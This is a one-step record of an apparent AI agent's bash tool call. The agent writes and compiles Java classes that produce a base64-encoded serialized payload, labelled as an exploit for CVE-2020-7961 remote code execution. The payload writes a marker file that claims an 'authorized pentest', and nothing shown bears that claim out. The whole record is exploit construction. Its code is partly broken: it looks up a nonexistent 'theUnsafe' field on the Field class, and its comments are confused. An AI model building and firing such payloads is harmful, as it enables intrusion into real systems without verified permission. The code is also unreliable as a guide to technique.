# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"mkdir -p /tmp/exp \u0026\u0026 cd /tmp/exp\ncat \u003e Exploit.java \u003c\u003c 'JEOF'\nimport java.io.*;\npublic class Exploit implements Serializable {\n    public Exploit() {\n        try {\n            PrintWriter w = new PrintWriter(\"/tmp/success\");\n            w.println(\"-CVE-2020-7961 RCE proof by authorized pentest\");\n            w.close();\n        } catch (Exception e) { }\n    }\n}\nJEOF\ncat \u003e Gen.java \u003c\u003c 'JEOF'\nimport java.io.*;\npublic class Gen {\n    public static void main(String[] a) throws Exception {\n        Class\u003c?\u003e c = Class.forName(\"Exploit\");\n        // use Sun reflection bypass to instantiate without constructor during deserialization is not needed;\n        // just serialize the class's ObjectStreamClass holder trick: serialize Object[] {new Exploit()}? We need constructor to NOT run at deser time.\n        // Simplest: serialize an ObjectStreamClass won't deserialize as object. Instead serialize instance created via sun.misc.Unsafe.\n        sun.misc.Unsafe u = (sun.misc.Unsafe) java.lang.reflect.Field.class.getDeclaredField(\"theUnsafe\") != null ? getU() : null;\n        Object o = u.allocateInstance(c);\n        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream(\"exp.ser\"));\n        oos.writeObject(o);\n        oos.close();\n        System.out.println(\"written\");\n    }\n    static sun.misc.Unsafe getU() throws Exception {\n        java.lang.reflect.Field f = sun.misc.Unsafe.class.getDeclaredField(\"theUnsafe\");\n        f.setAccessible(true);\n        return (sun.misc.Unsafe) f.get(null);\n    }\n}\nJEOF\ncp /tmp/Exploit.class /tmp/exp/ 2\u003e/dev/null\njavac -source 8 -target 8 Exploit.java 2\u003e\u00261 || javac Exploit.java 2\u003e\u00261\nls -la\necho --- compile gen ---\njavac Gen.java 2\u003e\u00261 | head -20 \u0026\u0026 java -cp . Gen \u0026\u0026 base64 -w0 exp.ser \u003e exp.b64 \u0026\u0026 head -c 100 exp.b64 \u0026\u0026 echo","timeout":60},"identifier":"compile_serializable_exploit"}
```

